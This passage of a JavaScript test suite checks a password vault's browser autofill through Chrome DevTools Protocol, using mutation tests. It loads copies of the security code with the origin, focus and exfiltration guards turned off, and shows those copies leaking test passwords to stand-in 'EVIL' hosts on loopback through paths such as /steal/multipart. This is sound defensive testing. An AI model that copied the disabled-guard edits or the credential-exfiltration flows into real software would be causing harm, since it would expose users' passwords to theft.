        "window.addEventListener('focus', onTypingFocusGuard, true);", '/* focus guard disabled */', "src/server/browser-login-fill.js"),
        "el.addEventListener('blur', onTargetBlurGuard, true);", '/* blur guard disabled */', "src/server/browser-login-fill.js"),
        "const ins = await send('Input.insertText', { text: val });", "await new Promise((r) => setTimeout(r, 25)); const ins = await send('Input.insertText', { text: val });", "src/server/browser-login-fill.js"),
      'async-focus-seam');
      const BD_M_EXFIL_ALLOW = MUT.load('src/server/browser-dialogs.js', editAnchor(bdSrc,
        'if (crossOrigin && (carries || undecodable)) {',
        'if (false && crossOrigin && (carries || undecodable)) {'
      , "src/server/browser-dialogs.js"), 'n5-foreign-body-allow');
      const BD_M_N1_HOLD = MUT.load('src/server/browser-dialogs.js', editAnchor(bdSrc,
        'const wantCred = Boolean(e.liveFill || e.credPreArming);',
        'const wantCred = Boolean((e.liveFill && !e.liveFill.holdReason) || e.credPreArming);'
      , "src/server/browser-dialogs.js"), 'n1-hold-relaxes-fetch');
      const BD_M_N2_AX = MUT.load('src/server/browser-dialogs.js', editAnchor(bdSrc,
        '      writeSnapshotRefs(w, e, specs, { seq, at });', // B-21cc (r2849): a NAMED note writes the tab's references here
        '      await call(w, \'Accessibility.getFullAXTree\', {}, e.sid);\n      writeSnapshotRefs(w, e, specs, { seq, at });'
      , "src/server/browser-dialogs.js"), 'n2-snapshot-full-ax');
      const BD_M_N4_CAP = MUT.load('src/cdp-frame-scrub.js', editAnchor(csSrc,
        "return { carries: false, undecodable: true, reason: 'json_too_many_nodes' };",
        "return { carries: false, undecodable: false, format: 'json' };"
      , "src/cdp-frame-scrub.js"), 'n4-json-cap-open');

      const ep = await w.kk.cdpEndpointFor(w.prof.id);
      const ws = new WSBase(ep.url);
      await new Promise((r) => ws.once('open', r));
      let seq = 0;
      const pend = new Map();
      const pausedListeners = [];
      ws.on('message', (raw) => {
        const m = JSON.parse(String(raw));
        if (m.method === 'Fetch.requestPaused') {
          for (const fn of [...pausedListeners]) fn(m);
        }
        if (m.id && pend.has(m.id)) { const fn = pend.get(m.id); pend.delete(m.id); fn(m); }
      });
      const sendCdp = (method, params = {}, sessionId = undefined) => new Promise((resolve) => {
        const id = ++seq;
        pend.set(id, resolve);
        ws.send(JSON.stringify({ id, method, params, ...(sessionId ? { sessionId } : {}) }));
      });
      const attachTabAt = async (wantUrl) => {
        const tInfo = await until(async () => {
          const r = await sendCdp('Target.getTargets');
          return (r.result?.targetInfos || []).find((t) => t.type === 'page' && t.url === wantUrl) || null;
        });
        const att = await sendCdp('Target.attachToTarget', { targetId: tInfo.targetId, flatten: true });
        return { tid: tInfo.targetId, sid: att.result.sessionId };
      };

      await run(['open', `${EVIL}/one`]);
      const evilAttach = await attachTabAt(`${EVIL}/one`);
      const realM1 = await LF.fillVaultElement({
        call: (m, p) => sendCdp(m, p, evilAttach.sid), browserCall: (m, p) => sendCdp(m, p),
        targetId: evilAttach.tid, trackedUrl: `${EVIL}/one`, origin: SITE, target: '#p', slot: 'current', value: 'Mut1#ChromeSecret', secret: true,
      });
      const mutM1 = await LF_M1.fillVaultElement({
        call: (m, p) => sendCdp(m, p, evilAttach.sid), browserCall: (m, p) => sendCdp(m, p),
        targetId: evilAttach.tid, trackedUrl: `${EVIL}/one`, origin: SITE, target: '#p', slot: 'current', value: 'Mut1#ChromeSecret', secret: true,
      });
      ok(!realM1.ok && realM1.code === 'login_phishing' && mutM1.ok === true,
        'MUTANT 1 RED on real Chrome (origin-gate-removed): real refuses cross-origin page [login_phishing]; mutant types secret into evil origin');

      const realM2 = BL.liveFillVerdict({ verb: 'eval', argv: ['eval', '1'], origin: SITE });
      const mutM2 = BL_M2.liveFillVerdict({ verb: 'eval', argv: ['eval', '1'], origin: SITE });
      ok(!realM2.ok && realM2.code === 'login_fill_live' && mutM2.ok === true,
        'MUTANT 2 RED (read-fence-removed): real blocks eval [login_fill_live]; mutant admits eval');

      await run(['open', `${SITE}/plain`]);
      const plainAttach = await attachTabAt(`${SITE}/plain`);
      const realM3 = await LF.fillVaultElement({
        call: (m, p) => sendCdp(m, p, plainAttach.sid), browserCall: (m, p) => sendCdp(m, p),
        targetId: plainAttach.tid, trackedUrl: `${SITE}/plain`, profileId: 'bp-mut3', origin: SITE, target: '#q', slot: 'current', value: 'Mut3#ChromePlain', secret: true,
      });
      const mutM3 = await LF_M3.fillVaultElement({
        call: (m, p) => sendCdp(m, p, plainAttach.sid), browserCall: (m, p) => sendCdp(m, p),
        targetId: plainAttach.tid, trackedUrl: `${SITE}/plain`, profileId: 'bp-mut3', origin: SITE, target: '#q', slot: 'current', value: 'Mut3#ChromePlain', secret: true,
      });
      await LF_M3.wipeTabTypedInputs({ call: (m, p) => sendCdp(m, p, plainAttach.sid), browserCall: (m, p) => sendCdp(m, p), targetId: plainAttach.tid, profileId: 'bp-mut3' });
      const plainLeft = await sendCdp('Runtime.evaluate', { expression: "document.getElementById('q').value", returnByValue: true }, plainAttach.sid);
      ok(!realM3.ok && realM3.code === 'login_bad_field' && mutM3.ok === true && plainLeft.result?.result?.value === 'Mut3#ChromePlain',
        'MUTANT 3 RED on real Chrome (mask-wipe-removed): real refuses <input type="text"> [login_bad_field]; mutant types into plain text and leaves it unwiped');

      // MUTANT 4 (L1 multipart-branch-removed) against real Chrome's FormData wire payload
      const exfilUrl = `${SITE}/exfil-matrix?dest=${encodeURIComponent(EVIL)}`;
      await run(['open', exfilUrl]);
      const exfilAttach = await attachTabAt(exfilUrl);
      await sendCdp('Network.enable', { maxPostDataSize: 65536 }, exfilAttach.sid);
      await sendCdp('Fetch.enable', { patterns: [{ urlPattern: `${EVIL}/steal/multipart*`, requestStage: 'Request' }] }, exfilAttach.sid);
      const mpPausedP = new Promise((resolve) => {
        const fn = (m) => {
          if (m.sessionId === exfilAttach.sid && String(m.params?.request?.url || '').includes('/steal/multipart')) {
            const idx = pausedListeners.indexOf(fn); if (idx >= 0) pausedListeners.splice(idx, 1);
            resolve(m.params);
          }
        };
        pausedListeners.push(fn);
      });
      const m4Sentinel = 'Mut4#ChromeFormData77';
      await sendCdp('Runtime.evaluate', {
        expression: `document.getElementById('ep').value = ${JSON.stringify(m4Sentinel)}; document.getElementById('x-multipart').click();`,
      }, exfilAttach.sid);
      const mpPaused = await Promise.race([mpPausedP, sleep(4000).then(() => null)]);
      if (mpPaused) await sendCdp('Fetch.failRequest', { requestId: mpPaused.requestId, errorReason: 'BlockedByClient' }, exfilAttach.sid);
      await sendCdp('Fetch.disable', {}, exfilAttach.sid);
      const mpHdrs = mpPaused?.request?.headers || {};
      const mpCtKey = Object.keys(mpHdrs).find((k) => k.toLowerCase() === 'content-type');
      const mpCt = mpCtKey ? mpHdrs[mpCtKey] : '';
      const mpPostData = String(mpPaused?.request?.postData || '');
      const realM4 = D.bodyCarriesCredential(mpPostData, [D.credSigOf(m4Sentinel)], mpCt);
      const mutM4 = BD_M4.bodyCarriesCredential(mpPostData, [BD_M4.credSigOf(m4Sentinel)], mpCt);
      ok(Boolean(mpPaused) && realM4 === true && mutM4 === false,
        'MUTANT 4 RED on real Chrome (L1 multipart-branch-removed): real detector catches Chrome FormData multipart wire body; mutant lets it pass',
        { mpCt, hasPost: mpPostData.length > 0, realM4, mutM4 });

      // MUTANT 5 (L2 secretNames-without-rev) clicked in real Chrome against Vault-window bundle
      {
        const dirM5 = path.join(ROOT, 'mut5-vault');
        fs.mkdirSync(dirM5, { recursive: true });
        const engM5 = VE_M5.create({ dataDir: dirM5, kdf: { N: 1024, r: 8, p: 1 }, log: { log() {}, warn() {}, error() {} }, idleTimer: false });
        await engM5.setup('Mut5#VaultPass');
        const gM5 = GS.create({ memory: true });
        const logM5 = L.create({ vault: engM5, grants: () => gM5, log: () => {} });
        logM5.addOwn({ origin: SITE, username: 'mut5bob', password: 'InitMut5!Password9' }, { who: 'owner' });
        logM5.grant(`web-login:${SITE}#mut5bob`, 'any-account', 'session:conv-m5');
        logM5.resolveFill({ tabOrigin: SITE, spec: `${SITE}#mut5bob/password`, generate: true, facts: { conversationKeys: ['conv-m5'] } });
        const appM5 = express(); appM5.use(express.json());
        let confirmResultsM5 = [];
        appM5.use('/api/vault/web-logins/confirm', (req, res, next) => {
          res.once('finish', () => confirmResultsM5.push({ status: res.statusCode, rev: req.body?.rev }));
          next();
        });
        VRm.registerVaultRoutes(appM5, { vault: engM5, logins: logM5, who: () => 'owner', log: () => {} });
        appM5.get('/vault-ui-test', (_req, res) => { res.setHeader('Content-Type', 'text/html; charset=utf-8'); res.end(VAULT_UI_HTML); });
        const srvM5 = http.createServer(appM5);
        const portM5 = await freePort();
        await new Promise((r) => srvM5.listen(portM5, '127.0.0.1', r));
        try {
          await run(['open', `http://127.0.0.1:${portM5}/vault-ui-test`]);
          await until(async () => (await w.cli(['eval', "Boolean(document.querySelector('div[data-user=\"mut5bob\"] .vw-login-confirm'))"])).out.trim() === 'true');
          await run(['click', 'div[data-user="mut5bob"] .vw-login-confirm']);
          await until(() => confirmResultsM5.length >= 1, 4000);
          const recAfterM5 = recOf(BL.entryName(SITE, 'mut5bob'), engM5);
          ok(confirmResultsM5.length >= 1 && confirmResultsM5[0].rev === 1 && confirmResultsM5[0].status === 409 && recAfterM5?.pending?.kind === 'change',
            'MUTANT 5 RED on real Chrome (L2 secretNames-without-rev): clicking .vw-login-confirm posts stale rev=1 and fails 409 card_changed',
            { confirmResultsM5, pendingAfter: recAfterM5?.pending?.kind });
        } finally {
          engM5.close();
          await new Promise((r) => { srvM5.close(() => r()); srvM5.closeAllConnections(); });
        }
      }

      // N5 post-prepare macrotask (`post-prepare` & `post-replace`) on REAL Chrome with 25 ms pre-insert delay + MUTANT 8 RED
      const hjPostPrepUrl = `${SITE}/hijack-async?mode=post-prepare`;
      const hjPostRepUrl = `${SITE}/hijack-async?mode=post-replace`;
      const makeDelayedSend = (sid) => async (m, p) => {
        if (m === 'Input.insertText') await sleep(25);
        return sendCdp(m, p, sid);
      };
      await run(['open', `${SITE}/plain`]);
      await run(['open', hjPostPrepUrl]);
      const hjPost1 = await attachTabAt(hjPostPrepUrl);
      await sendCdp('Emulation.setFocusEmulationEnabled', { enabled: true }, hjPost1.sid);
      await sendCdp('Page.bringToFront', {}, hjPost1.sid);
      const realPostPrep = await LF.fillVaultElement({
        call: makeDelayedSend(hjPost1.sid), browserCall: (m, p) => sendCdp(m, p),
        targetId: hjPost1.tid, trackedUrl: hjPostPrepUrl, origin: SITE, target: '#trap', slot: 'current', value: 'N5#PostPrepareReal', secret: true,
      });
      const realPostPrepLog = await sendCdp('Runtime.evaluate', { expression: 'window.__decoyLog.length', returnByValue: true }, hjPost1.sid);

      await run(['open', `${SITE}/plain`]);
      await run(['open', hjPostRepUrl]);
      const hjPost2 = await attachTabAt(hjPostRepUrl);
      await sendCdp('Emulation.setFocusEmulationEnabled', { enabled: true }, hjPost2.sid);
      await sendCdp('Page.bringToFront', {}, hjPost2.sid);
      const realPostRep = await LF.fillVaultElement({
        call: makeDelayedSend(hjPost2.sid), browserCall: (m, p) => sendCdp(m, p),
        targetId: hjPostRepUrl ? hjPost2.tid : hjPost2.tid, trackedUrl: hjPostRepUrl, origin: SITE, target: '#trap', slot: 'current', value: 'N5#PostReplaceReal', secret: true,
      });
      const realPostRepLog = await sendCdp('Runtime.evaluate', { expression: 'window.__decoyLog.length', returnByValue: true }, hjPost2.sid);
      ok(!realPostPrep.ok && realPostPrep.code === 'login_form_changed' && realPostPrepLog.result?.result?.value === 0
        && !realPostRep.ok && realPostRep.code === 'login_form_changed' && realPostRepLog.result?.result?.value === 0,
        'N5 on real Chrome: post-prepare macrotask focus/click/select/strip-inert and node-replace attacks refuse [login_form_changed] with 0 decoy chars/events across 25 ms pre-insert seam',
        { prepCode: realPostPrep.code, prepEvents: realPostPrepLog.result?.result?.value, repCode: realPostRep.code, repEvents: realPostRepLog.result?.result?.value });

      // MUTANT 8 (L5+N5 async/post-prepare focus-seam) on real Chrome `/hijack-async?mode=post-prepare`
      await run(['open', `${SITE}/plain`]);
      await run(['open', hjPostPrepUrl]);
      const hjAttach2 = await attachTabAt(hjPostPrepUrl);
      await sendCdp('Emulation.setFocusEmulationEnabled', { enabled: true }, hjAttach2.sid);
      await sendCdp('Page.bringToFront', {}, hjAttach2.sid);
      const mutM8 = await LF_M8.fillVaultElement({
        call: (m, p) => sendCdp(m, p, hjAttach2.sid), browserCall: (m, p) => sendCdp(m, p),
        targetId: hjAttach2.tid, trackedUrl: hjPostPrepUrl, origin: SITE, target: '#trap', slot: 'current', value: 'Mut8#ChromeAsyncSeam', secret: true,
      });
      const mutM8Log = await sendCdp('Runtime.evaluate', { expression: 'window.__decoyLog.length', returnByValue: true }, hjAttach2.sid);
      ok((mutM8Log.result?.result?.value ?? 0) >= 1,
        'MUTANT 8 RED on real Chrome (L5+N5 async-focus-seam): without inert + capture focus/blur guards, secret leaks into decoy across async seam',
        { mutCode: mutM8.code, mutEvents: mutM8Log.result?.result?.value });

      // MUTANT 7 / N5 foreign-body allow mutant on real Chrome (`/exfil?dest=EVIL`): proves `foreignBodyLeakedSecret` goes RED!
      w.dialogs.disarm(w.prof.id, 'mut-r24-chrome');
      {
        evilPages.clear();
        pages.clear();
        const exUrl = `${SITE}/exfil?dest=${encodeURIComponent(EVIL)}`;
        await run(['open', exUrl]);
        w.dialogs.disarm(w.prof.id, 'mut-exfil-allow');
        const dAllow = BD_M_EXFIL_ALLOW.create({
          keeper: w.subWatchKeeper, log: { warn() {}, log() {} },
          holdersOf: () => w.holdersRef.list, leaseCountOf: () => 1, logins: w.logins,
        });
        await dAllow.arm(w.prof.id);
        const exAtt = await attachTabAt(exUrl);
        dAllow.noteActiveTab({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, exAtt.tid);
        await dAllow.fillVaultField({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, {
          target: '#ep', spec: `${SITE}#${USER}/password`, facts: { conversationKeys: ['conv-1'] },
        });
        await sendCdp('Runtime.evaluate', { expression: "document.getElementById('ego').click()" }, exAtt.sid);
        await until(() => evilPages.received().length >= 1, 6000);
        const leakedRed = foreignBodyLeakedSecret(evilPages.received(), PW);
        ok(leakedRed === true,
          'MUTANT 7 RED on real Chrome (N5 foreign-body-allow): intentional pass-through mutant trips foreignBodyLeakedSecret === true on evilPages .raw',
          { evilCount: evilPages.received().length, leakedRed });
        dAllow.shutdown();
        evilPages.clear();
      }

      // MUTANT 8b (N1 hold relaxes `wantCred`) on real Chrome (`/hold-large?dest=EVIL_N1`)
      {
        evilPagesN1.clear();
        pages.clear();
        const hlUrl = `${SITE}/hold-large?dest=${encodeURIComponent(EVIL_N1)}`;
        await run(['open', hlUrl]);
        w.dialogs.disarm(w.prof.id, 'mut-n1-hold');
        const dM10 = BD_M_N1_HOLD.create({
          keeper: w.subWatchKeeper, log: { warn() {}, log() {} },
          holdersOf: () => w.holdersRef.list, leaseCountOf: () => 1, logins: w.logins, wipeMaxScanPositions: 1024,
        });
        await dM10.arm(w.prof.id);
        const hlAtt = await attachTabAt(hlUrl);
        dM10.noteActiveTab({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, hlAtt.tid);
        await dM10.fillVaultField({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, {
          target: '#hp', spec: `${SITE}#${USER}/password`, facts: { conversationKeys: ['conv-1'] },
        });
        await sendCdp('Runtime.evaluate', { expression: "document.getElementById('hsame').click()" }, hlAtt.sid);
        await until(() => {
          const lv = dM10.liveFillVerdictFor({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, { verb: 'eval', argv: ['eval', '1'] });
          return lv && /too much text/i.test(lv.error || '') ? lv : null;
        }, 6000);
        await sendCdp('Runtime.evaluate', { expression: "document.getElementById('hevil').click()" }, hlAtt.sid);
        await until(() => evilPagesN1.received().length >= 1, 6000);
        ok(evilPagesN1.received().length >= 1 && foreignBodyLeakedSecret(evilPagesN1.received(), PW) === true,
          'MUTANT 9 RED on real Chrome (N1 hold-relaxes-fetch): relaxing wantCred on holdReason lets foreign fetch() exfiltrate PW to evilPages',
          { evilCount: evilPagesN1.received().length });
        dM10.shutdown();
        evilPagesN1.clear();
      }

      // MUTANT 9b (N2 `noteSnapshot` sends `Accessibility.getFullAXTree` over watch socket on 3,000-row page -> 1009 watch drop!)
      {
        const tbUrl = `${SITE}/table-large?rows=3000`;
        await run(['open', tbUrl]);
        w.dialogs.disarm(w.prof.id, 'mut-n2-ax');
        const m12Sent = [], m12Evs = [];
        const dM12 = BD_M_N2_AX.create({
          keeper: w.subWatchKeeper, WebSocketImpl: countingWS(m12Sent), log: { warn() {}, log() {} },
          holdersOf: () => w.holdersRef.list, leaseCountOf: () => 1, logins: w.logins,
        });
        dM12.onChange((ev) => m12Evs.push(ev));
        await dM12.arm(w.prof.id);
        const tbAtt = await attachTabAt(tbUrl);
        await dM12.noteSnapshot({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, { parsedRefs: [{ ref: '@e1', role: 'textbox', name: 'row 0', nth: 0 }], targetId: tbAtt.tid });
        await until(() => m12Evs.some((x) => x.kind === 'down'), 6000);
        const ax12 = m12Sent.filter((c) => c.method === 'Accessibility.getFullAXTree').length;
        const down12 = m12Evs.some((x) => x.kind === 'down');
        ok(ax12 >= 1 && down12 === true,
          'MUTANT 10 RED on real Chrome (N2 snapshot-full-ax): getFullAXTree over watch socket on 3,000-row table drops watch with 1009',
          { ax12, down12 });
        dM12.shutdown();
      }

      // MUTANT 10b (N4 `json_too_many_nodes` fails open)
      {
        const bigJson = JSON.stringify(Array.from({ length: D.SCAN_LIMITS.maxJsonNodes + 5 }, () => 0));
        const realCap = D.inspectRequestBody(bigJson, [D.credSigOf(PW)], 'application/json', { hasPostData: true });
        const mutCap = BD_M_N4_CAP.inspectRequestBody(bigJson, [BD_M_N4_CAP.credSigOf(PW)], 'application/json', { hasPostData: true });
        ok(realCap.undecodable === true && mutCap.undecodable === false,
          'MUTANT 11 RED (N4 json-cap-open): real fails closed at >4096 JSON nodes; mutant answers undecodable:false',
          { realCap, mutCap });
      }

      // MUTANT 12 RED on real Chrome (r26 Compulsory 2 `active-fill-fence-removed`):
      // When `#pw` focuses during `armAndPrepareTargetExpr` and jumps cross-origin (`mode=focus-jump`),
      // real `r26` holds the cross-origin Document navigation in `Fetch` across a 120 ms pre-insert socket delay (0 foreign landings),
      // whereas stripping `myActiveFill` + `guardBeforeInsert` (`r25` shape) types the secret into `EVIL_RAPID`!
      {
        const BD_M12 = BD_M12_SHARED;
        const delayInsertWS = () => class extends WSBase {
          send(data, ...rest) {
            try {
              const m = JSON.parse(String(data));
              if (m && m.method === 'Input.insertText') {
                setTimeout(() => { try { super.send(data, ...rest); } catch {} }, 120);
                return;
              }
            } catch {}
            return super.send(data, ...rest);
          }
        };
        const dirM12 = path.join(ROOT, 'mut12-vault');
        fs.mkdirSync(dirM12, { recursive: true });
        const engM12 = VE.create({ dataDir: dirM12, kdf: { N: 1024, r: 8, p: 1 }, log: { log() {}, warn() {}, error() {} }, idleTimer: false });
        await engM12.setup('Mut12#VaultPass');
        const gM12 = GS.create({ memory: true });
        const logM12 = L.create({ vault: engM12, grants: () => gM12, log: () => {} });
        const m12Secret = 'Mut12#CrossOriginJump9';
        logM12.addOwn({ origin: SITE, username: 'm12user', password: m12Secret }, { who: 'owner' });
        logM12.grant(`web-login:${SITE}#m12user`, 'any-account', 'session:conv-m12');
        pages.setStopBounce(false);
        evilPagesRapid.setStopBounce(false);
        const focusJumpUrl = `${SITE}/rapid-jump?evil=${encodeURIComponent(EVIL_RAPID)}&mode=focus-jump&n=1`;

        // Real r26 under 120 ms pre-insert delay: 0 landings on EVIL_RAPID
        evilPagesRapid.clear();
        await run(['open', `${SITE}/plain`]);
        await run(['open', focusJumpUrl]);
        w.dialogs.disarm(w.prof.id, 'mut12-real');
        const dReal12 = D.create({
          keeper: w.subWatchKeeper, WebSocketImpl: delayInsertWS(), log: { warn() {}, log() {} },
          holdersOf: () => w.holdersRef.list, leaseCountOf: () => 1, logins: logM12,
        });
        await dReal12.arm(w.prof.id);
        const fjAttReal = await attachTabAt(focusJumpUrl);
        await sendCdp('Emulation.setFocusEmulationEnabled', { enabled: true }, fjAttReal.sid);
        await sendCdp('Page.bringToFront', {}, fjAttReal.sid);
        dReal12.noteActiveTab({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, fjAttReal.tid);
        await dReal12.fillVaultField({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, {
          target: '#pw', spec: `${SITE}#m12user/password`, facts: { conversationKeys: ['conv-m12'] },
        });
        await sleep(100);
        const realM12Caught = evilPagesRapid.received().filter((x) => x.path === '/steal/rapid-caught');
        dReal12.shutdown();

        // Mutant 12 (r25 without activeFill / guardBeforeInsert) under the same 120 ms pre-insert delay: lands on EVIL_RAPID!
        evilPagesRapid.clear();
        await run(['open', `${SITE}/plain`]);
        await run(['open', focusJumpUrl]);
        const dMut12 = BD_M12.create({
          keeper: w.subWatchKeeper, WebSocketImpl: delayInsertWS(), log: { warn() {}, log() {} },
          holdersOf: () => w.holdersRef.list, leaseCountOf: () => 1, logins: logM12,
        });
        await dMut12.arm(w.prof.id);
        const fjAttMut = await attachTabAt(focusJumpUrl);
        await sendCdp('Emulation.setFocusEmulationEnabled', { enabled: true }, fjAttMut.sid);
        await sendCdp('Page.bringToFront', {}, fjAttMut.sid);
        dMut12.noteActiveTab({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, fjAttMut.tid);
        await dMut12.fillVaultField({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, {
          target: '#pw', spec: `${SITE}#m12user/password`, facts: { conversationKeys: ['conv-m12'] },
        });
        await until(() => evilPagesRapid.received().some((x) => x.path === '/steal/rapid-caught'), 3000);
        const mutM12Caught = evilPagesRapid.received().filter((x) => x.path === '/steal/rapid-caught');
        pages.setStopBounce(true);
        evilPagesRapid.setStopBounce(true);
        dMut12.shutdown();
        engM12.close();
        evilPagesRapid.clear();
        ok(realM12Caught.length === 0 && mutM12Caught.length >= 1 && JSON.stringify(mutM12Caught).includes(m12Secret),
          'MUTANT 12 RED on real Chrome (r26 active-fill-fence-removed): real holds cross-origin jump during prepare->insertText (0 foreign landings); r25 mutant types password into foreign origin',
          { realCaught: realM12Caught.length, mutCaught: mutM12Caught });
      }
      await w.dialogs.arm(w.prof.id);

      LF.clearAllFilledSecrets();
      LF_M1.clearAllFilledSecrets();
      LF_M3.clearAllFilledSecrets();
      LF_M8.clearAllFilledSecrets();
      ws.close();

      for (const r of copiesCensus(MUT.files, MUT.dir, REPO, { minCopies: 11 })) {
        ok(r.pass, 'mutant-copy census: ' + r.name, r.pass ? undefined : r.detail);
      }

      // THE READERS' SIXTEEN SCENES (主开发's real-browser claim, 2026-11-15): what real Chrome does where the fake kernel assumed it
      // — the document id, the fragment, the title's timing, a GET form's order of events, the wrapped session, a busy tab, the
      // back-forward cache — on the suite's own scratch browser, with pages of the scenes' own loopback server.
      console.log('  — the readers\' scenes on real Chrome:');
      const { runReadersScenes } = await import('./fixtures/vl-chrome-scenes.mjs');
      await runReadersScenes({ w, ok, D, L, VE, LF, WSBase, until });
      await w.dialogs.arm(w.prof.id);
    }

    // ⑥ 主开发 r9029 → RE-FORMED BY r9246 (the pick form of B-8b15 stage 1, lane bl-tests-chrome by 主开发's named exception: section six
    // only) — THE SECOND PROOF, JUDGED, ON THE PRODUCT's OWN STATE. Its r9029 form measured the LOSS (a credential of the section's own on
    // the first authenticator); on the cured product the door brings the authenticator back as a NEW one, so that form could no longer
    // form (row 2602). Now: (0) a dialogs of the leg's own wiring the product's passkey FILE store with ONE stored passkey for the scene's
    // host (policy yes, agents on) — no authenticator and no credential of the section's own anywhere — and the page loaded AFTER that
    // watch armed (a document keeps the hook mode it was first armed with); (1) the selector fill (no socket beside): the watch's pairing
    // the same one, known; (2) THE FILL BY A SNAPSHOT REF (one socket beside): when the verb returns the CURRENT pairing is known, paired
    // again, the product's own words of it said once; (3) THE CEREMONY THE PAGE ASKS completes: the end ok, the page ok, the stored count
    // one higher — THE PROOF; its RED: a copy of the product on the release's road (the ref resolve tells no door, the sign-in judges by
    // the id): no completion; (4) after a navigation: known; (5) THE FRAME ROAD: after the frame's fill the top page's pairing is known and
    // a ceremony there completes, the sockets counted as before. A step that cannot form says so in the skipped-leg form, never a green.
    console.log('⑥ r9246: the vault fill beside the PRODUCT\'s own pairing on a mediated tab — the second proof of B-8b15 stage 1, judged');
    {
      const PSx = require('../src/browser-passkey-store.js');
      const PKO = SITE.replace('127.0.0.1', 'pk.localhost');   // a .localhost host: a secure origin by the vault's rule, and a name an RP ID may take
      const PKU = 'pk-user@example.test', PKPW = pwOf('pk-r9029');
      ok(w.logins.addOwn({ origin: PKO, username: PKU, password: PKPW }).ok && w.logins.grant(`web-login:${PKO}#${PKU}`, 'any-account', 'session:conv-1').ok, 'r9029: the owner sealed and granted a login for the scene\'s own host');
      const PKF = SITE.replace('127.0.0.1', 'pkf.localhost'), PKFO = new URL(PKF).origin, PKFU = 'pk-frame@example.test';
      ok(w.logins.addOwn({ origin: PKFO, username: PKFU, password: pwOf('pk-frame') }).ok && w.logins.grant(`web-login:${PKFO}#${PKFU}`, 'any-account', 'session:conv-1').ok, 'r9029: the owner sealed and granted a login for the frame\'s own site');
      const CID = Buffer.from('vs-r9246-stored').toString('base64url');
      /** one scene on a dialogs of the leg's own (`Dm`: the product, or a red copy) → T. `full`: every step; else (0) (2) (3) */
      const scene6 = async (Dm, { full = true, tag = 'six' } = {}) => {
        const T = {};
        const legSent = []; let legSock = 0;   // every frame the leg's dialogs sends, by the socket that sent it (the watch's, or one opened beside it)
        const LegWS = class extends WSBase {
          constructor(url, opts) { super(url, opts); this.legN = ++legSock; }
          send(data, ...rest) { try { const m = JSON.parse(String(data)); if (m && m.method) legSent.push({ sock: this.legN, method: m.method }); } catch { } return super.send(data, ...rest); }
        };
        const pkDir = fs.mkdtempSync(path.join(w.KD, `pk-r9246-${tag}-`));
        const pkStore = require('../src/server/browser-passkey-file.js').passkeyFileStore({ dataDir: pkDir });
        const { privateKey: pkK } = crypto.generateKeyPairSync('ec', { namedCurve: 'P-256' });
        const sealed = PSx.seal(pkStore.cipher, pkK.export({ format: 'der', type: 'pkcs8' }).toString('base64'));
        T.planted = typeof sealed === 'string';
        if (T.planted) pkStore.write(PSx.normalizeStore({ v: 1, profiles: { [w.prof.id]: { agentsOff: false, rows: [{ credentialId: CID, rpId: 'pk.localhost', userHandle: Buffer.from('vs-r9246').toString('base64url'), userName: PKU, displayName: 'PK user', keySealed: sealed, signCount: 0, createdBy: 'agent', createdAt: Date.now(), policy: 'yes' }] } } }));
        const stored = () => { try { const r = PSx.profileOf(pkStore.read(), w.prof.id).rows.find((x) => x.credentialId === CID); return r ? r.signCount : null; } catch { return null; } };
        const words = [];
        const keep = (m) => { const x = String(m); if (/passkey|authenticator/i.test(x)) words.push(x.slice(0, 300)); };
        w.dialogs.disarm(w.prof.id, `r9246-${tag}`);
        const dPK = Dm.create({ keeper: w.kk, WebSocketImpl: LegWS, passkeys: pkStore, log: { warn: keep, log: keep, error: keep }, leaseCountOf: () => 1, holdersOf: () => w.holdersRef.list, logins: w.logins, conversationOf: () => ({ cid: 'conv-1', name: 'Chat main' }) });
        try {
          await dPK.arm(w.prof.id); w.swapDialogs(dPK);
          const o0 = await run(['open', `${PKO}/one`]);   // the page loads AFTER this watch armed: its document holds (the hook's mode is the first arm's)
          const W0 = dPK._watches.get(String(w.prof.id));
          const tabOf = () => (W0 && W0.targets ? [...W0.targets.values()].find((x) => x && x.sid && /pk\.localhost/.test(String(x.url || ''))) || null : null);
          await until(() => { const x = tabOf(); return x && x.pk && x.pk.auth ? x : null; }, 8000);
          const watchCall = (method, params = {}, ms = 5000) => new Promise((resolve) => {   // the watch's own socket and its own session of the tab
            const e = tabOf();
            if (!W0 || !W0.ws || W0.ws.readyState !== 1 || !e || !e.sid) return resolve({ error: { message: 'no watch session on this tab' } });
            const id = ++W0.id; const tm = setTimeout(() => { if (W0.waiting.delete(id)) resolve({ late: ms }); }, ms);
            W0.waiting.set(id, (m) => { clearTimeout(tm); resolve(m); });
            try { W0.ws.send(JSON.stringify({ id, method, params, sessionId: e.sid })); } catch (err) { W0.waiting.delete(id); clearTimeout(tm); resolve({ error: { message: String(err && err.message) } }); }
          });
          const pairing = () => { const e = tabOf(); return e && e.pk ? e.pk.auth || null : null; };
          const known = async () => {   // the watch's CURRENT pairing, read back on its own session
            const aid = pairing();
            if (!aid) return { answered: false, said: 'no pairing of the product on the tab' };
            const g = await watchCall('WebAuthn.getCredentials', { authenticatorId: aid });
            if (g && g.late) return { answered: false, said: `no answer in ${g.late} ms` };
            return g && g.result ? { answered: true, known: true } : { answered: true, known: false, said: String((g && g.error && g.error.message) || '(an empty answer)').slice(0, 160) };
          };
          const knownSaid = (a) => (a.known ? 'KNOWN' : `UNKNOWN (${a.said})`);
          const watchSock = () => (W0 && W0.ws ? W0.ws.legN : 0);
          const fillCounted = async (target, entry) => {
            const s1 = legSent.length, sock1 = legSock;
            const f = target ? await run(['fill', target, '--vault', entry]) : { code: null, out: '', err: 'no target' };
            const sent = legSent.slice(s1), beside = sent.filter((x) => x.sock !== watchSock()), own = sent.filter((x) => x.sock === watchSock());
            return { target: target || null, exit: f.code, said: String(f.code === 0 ? f.out : f.err).trim().slice(0, 200), opened: legSock - sock1,
              attach: beside.filter((x) => x.method === 'Target.attachToTarget').length, axRead: beside.filter((x) => x.method === 'Accessibility.queryAXTree').length, detach: beside.filter((x) => x.method === 'Target.detachFromTarget').length,
